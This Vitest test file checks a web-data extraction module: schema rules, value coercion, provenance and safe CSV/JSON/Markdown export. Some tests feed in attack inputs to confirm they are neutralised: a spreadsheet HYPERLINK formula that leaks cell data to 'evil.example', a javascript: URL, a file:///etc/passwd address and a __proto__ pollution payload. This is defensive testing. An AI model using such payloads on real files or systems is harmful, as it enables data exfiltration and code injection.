import { describe, expect, it } from "vitest";
import { REDACTED_PLACEHOLDER } from "./agents.js";
import { IpcValidationError } from "./ipc-validation.js";
import {
  buildRow,
  cellText,
  coerceCell,
  collectRows,
  createExtractionSchema,
  describeExtraction,
  ExtractionError,
  isExtractableUrl,
  MAX_EXTRACTION_COLUMNS,
  neutraliseForSpreadsheet,
  normaliseEvidence,
  parseExtractionSchemaPayload,
  toCsv,
  toJson,
  toMarkdown,
  type EvidenceRef,
  type ExtractionColumn,
  type ExtractionSchema,
  type ExtractionSchemaDraft,
  type RowDraft
} from "./extraction.js";

function column(overrides: Partial<ExtractionColumn> = {}): ExtractionColumn {
  return { id: "name", label: "Name", type: "text", description: "", required: false, ...overrides };
}

function schema(overrides: Partial<ExtractionSchemaDraft> = {}): ExtractionSchema {
  return createExtractionSchema({
    columns: [column()],
    requireSourceUrl: false,
    ...overrides
  });
}

function evidence(overrides: Partial<EvidenceRef> = {}): EvidenceRef {
  return {
    sourceTabId: "tab-1",
    sourceUrl: "https://example.com/listings",
    pageGeneration: 3,
    locatorDescription: "the second table",
    quotedText: "Widget",
    capturedAt: 1_700_000_000_000,
    ...overrides
  };
}

function draft(values: Record<string, unknown>, overrides: Partial<RowDraft> = {}): RowDraft {
  return { rowId: "row-1", values, ...overrides };
}

describe("schema construction", () => {
  it("refuses a schema with no columns", () => {
    expect(() => createExtractionSchema({ columns: [] })).toThrow(ExtractionError);
  });

  it("refuses duplicate column ids", () => {
    expect(() =>
      createExtractionSchema({ columns: [column(), column()] })
    ).toThrow(ExtractionError);
  });

  it("refuses more columns than a table can be reviewed as", () => {
    const columns = Array.from({ length: MAX_EXTRACTION_COLUMNS + 1 }, (_unused, index) =>
      column({ id: `c${index}` })
    );
    expect(() => createExtractionSchema({ columns })).toThrow(ExtractionError);
  });

  /*
   * The rule a bare "deduplicate-by-column" string cannot express. A policy that
   * cannot name its key is not one an executor can apply, and silently reading it
   * as "keep" would produce a dataset with the duplicates the user asked to lose.
   */
  it("refuses a deduplication rule naming a column that is not there", () => {
    expect(() =>
      createExtractionSchema({
        columns: [column()],
        duplicatePolicy: { kind: "deduplicate", columnId: "url" }
      })
    ).toThrow(ExtractionError);
  });

  it("clamps the row and page limits rather than trusting them", () => {
    const built = createExtractionSchema({ columns: [column()], rowLimit: 9_999_999, pageLimit: 0 });
    expect(built.rowLimit).toBe(1000);
    expect(built.pageLimit).toBe(1);
  });

  it("requires a source url unless the author said otherwise", () => {
    expect(createExtractionSchema({ columns: [column()] }).requireSourceUrl).toBe(true);
  });
});

describe("cell text", () => {
  it("strips bidi overrides so a cell reads as what it holds", () => {
    expect(cellText("Widget ‮XYZ").text).toBe("Widget XYZ");
  });

  it("scrubs a credential a scraped page happened to contain", () => {
    const { text } = cellText("contact key sk-ant-api03-AAAAAAAAAAAAAAAAAAAA");
    expect(text).toContain(REDACTED_PLACEHOLDER);
    expect(text).not.toContain("sk-ant-api03");
  });

  it("reports truncation rather than silently shortening", () => {
    const { truncated } = cellText("x".repeat(50), 10);
    expect(truncated).toBe(true);
  });
});

describe("coercion", () => {
  it("refuses a number that is really text with a number in it", () => {
    const { value, issues } = coerceCell("12 items", column({ id: "count", type: "number" }));
    // The page's own words are kept so the reviewer can see what was there.
    expect(value).toBe("12 items");
    expect(issues[0]?.code).toBe("type-mismatch");
  });

  it("reads a real number", () => {
    expect(coerceCell("42.5", column({ id: "n", type: "number" })).value).toBe(42.5);
  });

  it("reads money with its ornaments removed", () => {
    expect(coerceCell("$1,299.00", column({ id: "p", type: "currency" })).value).toBe(1299);
  });

  it("refuses a date that does not exist", () => {
    const { value, issues } = coerceCell("2025-02-30", column({ id: "d", type: "date" }));
    expect(value).toBe("2025-02-30");
    expect(issues[0]?.code).toBe("type-mismatch");
  });

  it("refuses a date shape it cannot verify", () => {
    expect(coerceCell("March 3rd", column({ id: "d", type: "date" })).issues[0]?.code).toBe(
      "type-mismatch"
    );
  });

  it("accepts a real calendar date", () => {
    expect(coerceCell("2025-02-28", column({ id: "d", type: "date" })).issues).toEqual([]);
  });

  it("flags a url whose scheme the browser would refuse", () => {
    const { issues } = coerceCell("javascript:alert(1)", column({ id: "u", type: "url" }));
    expect(issues[0]?.code).toBe("unsafe-url");
  });

  it("reads booleans written the way a page writes them", () => {
    expect(coerceCell("Yes", column({ id: "b", type: "boolean" })).value).toBe(true);
    expect(coerceCell("no", column({ id: "b", type: "boolean" })).value).toBe(false);
  });

  it("treats an absent value as absent rather than as a mismatch", () => {
    expect(coerceCell(null, column({ id: "n", type: "number" }))).toEqual({
      value: null,
      issues: []
    });
  });
});

describe("row building", () => {
  it("gives every row the schema's shape, not the page's", () => {
    const built = buildRow(
      schema({ columns: [column({ id: "name" }), column({ id: "price", type: "currency" })] }),
      draft({ name: "Widget", price: "$5", email: "someone@example.com" })
    );

    expect(Object.keys(built.values).sort()).toEqual(["name", "price"]);
    // A column nobody reviewed cannot arrive by being returned.
    expect(built.values["email"]).toBeUndefined();
  });

  it("flags a missing required value", () => {
    const built = buildRow(
      schema({ columns: [column({ required: true })] }),
      draft({ name: "" })
    );
    expect(built.state).toBe("flagged");
    expect(built.issues[0]?.code).toBe("missing-required");
  });

  it("rejects the row when the author chose reject-row", () => {
    const built = buildRow(
      schema({ columns: [column({ required: true })], missingValuePolicy: "reject-row" }),
      draft({ name: null })
    );
    expect(built.state).toBe("rejected");
  });

  it("accepts a hole when the author chose null", () => {
    const built = buildRow(
      schema({ columns: [column({ required: true })], missingValuePolicy: "null" }),
      draft({ name: null })
    );
    expect(built.state).toBe("accepted");
  });

  it("still flags a bad type when the author chose null for missing values", () => {
    const built = buildRow(
      schema({
        columns: [column({ id: "n", type: "number", required: true })],
        missingValuePolicy: "null"
      }),
      draft({ n: "not a number" })
    );
    expect(built.state).toBe("flagged");
  });

  it("flags a row with no provenance when the schema asked for it", () => {
    const built = buildRow(schema({ requireSourceUrl: true }), draft({ name: "Widget" }));
    expect(built.issues.some((issue) => issue.code === "no-source-url")).toBe(true);
  });

  it("keeps provenance when it is there", () => {
    const built = buildRow(
      schema({ requireSourceUrl: true }),
      draft({ name: "Widget" }, { evidence: [evidence()] })
    );
    expect(built.state).toBe("accepted");
    expect(built.evidence[0]?.pageGeneration).toBe(3);
  });
});

describe("evidence", () => {
  it("drops a reference whose source is not a real page address", () => {
    expect(normaliseEvidence({ ...evidence(), sourceUrl: "file:///etc/passwd" })).toBeNull();
  });

  it("bounds the quoted excerpt", () => {
    const long = normaliseEvidence({ ...evidence(), quotedText: "x".repeat(5000) });
    expect((long?.quotedText ?? "").length).toBeLessThanOrEqual(300);
  });

  it("gates evidence urls the same way a bookmark is gated", () => {
    expect(isExtractableUrl("https://user:pw@example.com")).toBe(false);
    expect(isExtractableUrl("https://example.com")).toBe(true);
  });
});

describe("collection", () => {
  it("stops at the row limit and says that it did", () => {
    const drafts = Array.from({ length: 10 }, (_unused, index) =>
      draft({ name: `Item ${index}` }, { rowId: `row-${index}` })
    );
    const result = collectRows(schema({ rowLimit: 4 }), drafts);

    expect(result.rows).toHaveLength(4);
    expect(result.summary.truncated).toBe(true);
    expect(describeExtraction(result.summary)).toContain("Stopped at the row limit.");
  });

  /*
   * Marked, not dropped. A silently shorter dataset is one nobody can audit
   * against the count they were shown.
   */
  it("marks duplicates rather than making them disappear", () => {
    const result = collectRows(
      schema({ duplicatePolicy: { kind: "deduplicate", columnId: "name" } }),
      [
        draft({ name: "Widget" }, { rowId: "row-1" }),
        draft({ name: "widget " }, { rowId: "row-2" }),
        draft({ name: "Gadget" }, { rowId: "row-3" })
      ]
    );

    expect(result.rows).toHaveLength(3);
    expect(result.rows[1]?.state).toBe("rejected");
    expect(result.summary.duplicates).toBe(1);
    expect(result.summary.accepted).toBe(2);
  });

  it("does not collapse rows that are merely both blank in the key column", () => {
    const result = collectRows(
      schema({ duplicatePolicy: { kind: "deduplicate", columnId: "name" } }),
      [draft({ name: "" }, { rowId: "row-1" }), draft({ name: "" }, { rowId: "row-2" })]
    );

    expect(result.rows.every((row) => row.state !== "rejected")).toBe(true);
  });

  it("reports a partial result as partial", () => {
    const result = collectRows(
      schema({ columns: [column({ required: true }), column({ id: "n", type: "number" })] }),
      [
        draft({ name: "Widget", n: "1" }, { rowId: "row-1" }),
        draft({ name: "", n: "2" }, { rowId: "row-2" })
      ]
    );

    const sentence = describeExtraction(result.summary);
    expect(sentence).toContain("2 rows extracted");
    expect(sentence).toContain("1 valid");
    expect(sentence).toContain("1 missing a required field");
  });
});

describe("artifacts", () => {
  /*
   * The security control in this file. A cell beginning `=` is inert in the
   * preview and becomes a live outbound request when the CSV is opened in a
   * spreadsheet - and the row came from a page that chose that text.
   */
  it("neutralises a cell that a spreadsheet would run as a formula", () => {
    for (const lead of ["=", "+", "-", "@"]) {
      expect(neutraliseForSpreadsheet(`${lead}HYPERLINK("http://x")`)).toBe(
        `'${lead}HYPERLINK("http://x")`
      );
    }
  });

  it("leaves an ordinary value alone", () => {
    expect(neutraliseForSpreadsheet("Widget")).toBe("Widget");
  });

  it("writes a formula-shaped cell into the CSV already neutralised", () => {
    const result = collectRows(schema(), [
      draft({ name: '=HYPERLINK("http://evil.example/"&A1,"click")' })
    ]);

    const csv = toCsv(result);
    expect(csv).toContain("\"'=HYPERLINK");
    expect(csv).not.toContain('"=HYPERLINK');
  });

  it("quotes and escapes text that would otherwise shift the columns", () => {
    const result = collectRows(schema(), [draft({ name: 'a,b "quoted"' })]);
    expect(toCsv(result)).toContain('"a,b ""quoted"""');
  });

  it("appends the source column when the schema requires provenance", () => {
    const result = collectRows(schema({ requireSourceUrl: true }), [
      draft({ name: "Widget" }, { evidence: [evidence()] })
    ]);

    const csv = toCsv(result);
    expect(csv).toContain('"Source"');
    expect(csv).toContain("https://example.com/listings");
  });

  it("leaves rejected rows out of the exported file", () => {
    const result = collectRows(
      schema({ columns: [column({ required: true })], missingValuePolicy: "reject-row" }),
      [draft({ name: "Widget" }, { rowId: "row-1" }), draft({ name: "" }, { rowId: "row-2" })]
    );

    const lines = toCsv(result).trim().split("\r\n");
    expect(lines).toHaveLength(2);
  });

  it("carries issues and provenance in the JSON that the CSV cannot", () => {
    const result = collectRows(schema({ columns: [column({ required: true })] }), [
      draft({ name: "" })
    ]);

    const parsed = JSON.parse(toJson(result)) as {
      readonly rows: readonly { readonly issues: readonly { readonly code: string }[] }[];
      readonly summary: { readonly missingRequired: number };
    };

    expect(parsed.summary.missingRequired).toBe(1);
    expect(parsed.rows[0]?.issues[0]?.code).toBe("missing-required");
  });

  it("escapes a pipe so a Markdown row cannot end early", () => {
    const result = collectRows(schema(), [draft({ name: "a | b" })]);
    expect(toMarkdown(result)).toContain("a \\| b");
  });

  it("ends the Markdown report with the honest count", () => {
    const result = collectRows(schema(), [draft({ name: "Widget" })]);
    expect(toMarkdown(result)).toContain("1 row extracted, 1 valid.");
  });
});

describe("payload validation", () => {
  it("refuses a column type this build does not understand", () => {
    expect(() =>
      parseExtractionSchemaPayload({
        columns: [{ id: "a", label: "A", type: "email" }]
      })
    ).toThrow(IpcValidationError);
  });

  it("refuses a deduplication policy that names no column", () => {
    expect(() =>
      parseExtractionSchemaPayload({
        columns: [{ id: "a", label: "A", type: "text" }],
        duplicatePolicy: { kind: "deduplicate" }
      })
    ).toThrow(IpcValidationError);
  });

  it("refuses a row limit past the ceiling", () => {
    expect(() =>
      parseExtractionSchemaPayload({
        columns: [{ id: "a", label: "A", type: "text" }],
        rowLimit: 100_000
      })
    ).toThrow(IpcValidationError);
  });

  it("refuses a payload carrying a prototype-polluting key", () => {
    expect(() =>
      parseExtractionSchemaPayload(JSON.parse('{"__proto__":{"x":1},"columns":[]}'))
    ).toThrow(IpcValidationError);
  });
});
